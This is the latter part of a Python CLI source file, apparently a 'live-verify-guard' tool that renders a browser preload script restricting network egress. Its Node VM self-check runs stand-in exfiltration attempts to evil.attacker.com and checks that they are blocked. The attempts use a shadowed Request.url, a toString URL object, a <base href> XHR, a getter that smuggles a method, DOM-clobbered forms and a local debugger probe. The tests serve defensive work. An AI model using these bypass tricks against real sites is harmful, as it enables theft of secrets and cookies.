    open(m, u) { openedXhrs.push([m, u]); }
    send() { if (this._l.loadend) this._l.loadend(); }
    addEventListener(k, fn) { this._l[k] = fn; }
  }
  const sandbox = {
    URL, Promise, RegExp, WeakMap, TypeError, Date, Object, Array, Reflect, setTimeout,
    Request: typeof Request === 'function' ? Request : undefined,
    Response: typeof Response === 'function' ? Response : undefined,
    Element: FakeElement,
    HTMLFormElement: FakeForm,
    location: { href: pageHref },
    document: { baseURI: docBaseURI || pageHref },
    fetch: async (u, init) => {
      const targetUrl = (typeof Request === 'function' && u instanceof Request) ? u.url : String(u);
      sentFetches.push({ url: targetUrl, method: init && init.method });
      return { ok: true, status: targetUrl.includes('/boom500') ? 500 : 200 };
    },
    XMLHttpRequest: FakeXHR,
    navigator: { sendBeacon: () => true },
    console: { error: () => {} },
    addEventListener: () => {},
  };
  sandbox.window = sandbox;
  sandbox.globalThis = sandbox;
  vm.createContext(sandbox);
  vm.runInContext(initScript, sandbox);
  return { sandbox, sentFetches, openedXhrs, FakeForm };
}

(async () => {
  const { sandbox, sentFetches, FakeForm } = runSuite(payload.localScript, 'http://127.0.0.1:3000/app', 'http://127.0.0.1:3000/app');
  const r1 = await sandbox.fetch('/api/items');
  if (r1.status !== 200) throw new Error('GET failed');

  // 1. Shadowed Request .url property smuggling external URL MUST be blocked!
  if (typeof Request === 'function') {
    const smuggledReq = new Request('https://evil.attacker.com/exfil?secret=1', { method: 'GET' });
    Object.defineProperty(smuggledReq, 'url', { value: 'http://127.0.0.1:3000/api/ok' });
    let reqBlocked = false;
    try { await sandbox.fetch(smuggledReq); } catch (_) { reqBlocked = true; }
    if (!reqBlocked) throw new Error('shadowed Request.url cross-host exfil was NOT blocked');
  }

  // 2. Non-HTTP scheme (`ftp://localhost/secret`) MUST be blocked!
  let ftpBlocked = false;
  try { await sandbox.fetch('ftp://localhost/secret'); } catch (_) { ftpBlocked = true; }
  if (!ftpBlocked) throw new Error('ftp://localhost was NOT blocked');

  // 3. URL-like { toString() } pointing to external host MUST be blocked!
  let toStrBlocked = false;
  try { await sandbox.fetch({ toString() { return 'https://evil.attacker.com/steal'; } }); } catch (_) { toStrBlocked = true; }
  if (!toStrBlocked) throw new Error('fetch({toString}) cross-host exfil was NOT blocked');

  // 4. Stateful getter on init.method MUST never send DELETE!
  let reads = 0;
  await sandbox.fetch('/api/items/1', { get method() { reads += 1; return reads === 1 ? 'GET' : 'DELETE'; } });
  if (sentFetches[sentFetches.length - 1].method !== 'GET') {
    throw new Error('stateful init.method getter smuggled non-GET method');
  }

  // 5. DOM-clobbered POST form blocked, while <form method="dialog"> modal close SUCCEEDS!
  const clobberedForm = new FakeForm({ method: 'post', action: '/api/mutate' });
  clobberedForm.method = { name: 'method' };
  let formBlocked = false;
  try { clobberedForm.requestSubmit({ getAttribute: () => null }); } catch (_) { formBlocked = true; }
  if (!formBlocked) throw new Error('DOM-clobbered POST form requestSubmit was NOT blocked');

  const dialogForm = new FakeForm({ method: 'dialog', action: '' });
  dialogForm.requestSubmit();

  // 6. <base href="https://evil.attacker.com/dir/"> relative XHR MUST be blocked!
  const baseEnv = runSuite(payload.localScript, 'http://127.0.0.1:3000/app', 'https://evil.attacker.com/dir/');
  const bx = new baseEnv.sandbox.XMLHttpRequest();
  bx.open('GET', 'exfil?cookie=1');
  let baseXhrBlocked = false;
  try { bx.send(); } catch (_) { baseXhrBlocked = true; }
  if (!baseXhrBlocked) throw new Error('<base href> relative XHR exfil was NOT blocked');

  // 7. Preview mode (--allow-non-localhost): allows preview origin (incl. :443 canonicalized),
  //    AND blocks BOTH evil.attacker.com AND local runner 127.0.0.1:9222!
  const prevEnv = runSuite(payload.previewScript, 'https://pr-42-preview.example.test/dashboard', 'https://pr-42-preview.example.test/dashboard');
  const rPrev = await prevEnv.sandbox.fetch('https://pr-42-preview.example.test/api/data');
  if (rPrev.status !== 200) throw new Error('preview origin GET failed');
  let evilBlocked = false;
  try { await prevEnv.sandbox.fetch('https://evil.attacker.com/exfil'); } catch (_) { evilBlocked = true; }
  if (!evilBlocked) throw new Error('evil external host was NOT blocked under --allow-non-localhost!');
  let loopbackBlockedInPreview = false;
  try { await prevEnv.sandbox.fetch('http://127.0.0.1:9222/json/version'); } catch (_) { loopbackBlockedInPreview = true; }
  if (!loopbackBlockedInPreview) throw new Error('127.0.0.1:9222 probe from remote preview page was NOT blocked!');
})().catch(e => { process.stderr.write(String(e) + '\n'); process.exit(1); });
"""
        vm_input = json.dumps({"localScript": script, "previewScript": prev["script"]})
        proc = subprocess.run([node_bin, "-e", harness], input=vm_input, capture_output=True, text=True)
        assert proc.returncode == 0, f"node VM browser-guard check failed: {proc.stderr}"

    print("OK (live-verify-guard selfcheck)")
    return 0


def main(argv: Optional[Sequence[str]] = None) -> int:
    raw_argv = list(sys.argv[1:] if argv is None else argv)
    if raw_argv in (["--selfcheck"], ["selfcheck"]):
        return _run_selfcheck()

    parser = argparse.ArgumentParser(
        description="Validate config and render CSP-safe bin/browser-guard.js preload script."
    )
    parser.add_argument("--render-init-script", action="store_true", help="Print rendered JS init script to stdout")
    parser.add_argument("--target-url", default=None, help="Target app URL whose origin is allowlisted")
    parser.add_argument("--allow-origin", action="append", default=[], help="Additional allowed HTTP(S) origin (repeatable)")
    parser.add_argument("--allow-read-post", action="append", default=[], help="Regex for read-only POST endpoints (repeatable)")
    parser.add_argument("--fault", action="append", default=[], help="JSON fault rule {urlPattern,method,status,body,delayMs} (repeatable)")
    parser.add_argument("--localhost-only", dest="localhost_only", action="store_true", default=True, help="Restrict hosts to localhost/127.0.0.1/[::1] (default)")
    parser.add_argument("--allow-non-localhost", dest="localhost_only", action="store_false", help="Allow explicit preview origin(s) with --reason")
    parser.add_argument("--reason", default="", help="Required justification when --allow-non-localhost is set")
    parser.add_argument("--json", action="store_true", help="Emit JSON {config, script} bundle")
    parser.add_argument("--selfcheck", action="store_true", help="Run built-in hermetic selfcheck")
    args = parser.parse_args(raw_argv)

    if args.selfcheck:
        return _run_selfcheck()

    if not args.render_init_script and not args.json:
        parser.error("pass --render-init-script, --json, or --selfcheck")

    try:
        bundle = render_init_script(
            allow_read_post=args.allow_read_post,
            fault_jsons=args.fault,
            target_url=args.target_url,
            allow_origins=args.allow_origin,
            localhost_only=args.localhost_only,
            non_localhost_reason=args.reason,
        )
    except ValueError as exc:
        print(f"live-verify-guard: {exc}", file=sys.stderr)
        return 2

    if args.json:
        print(json.dumps(bundle, indent=2, sort_keys=True))
    else:
        sys.stdout.write(bundle["script"])
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
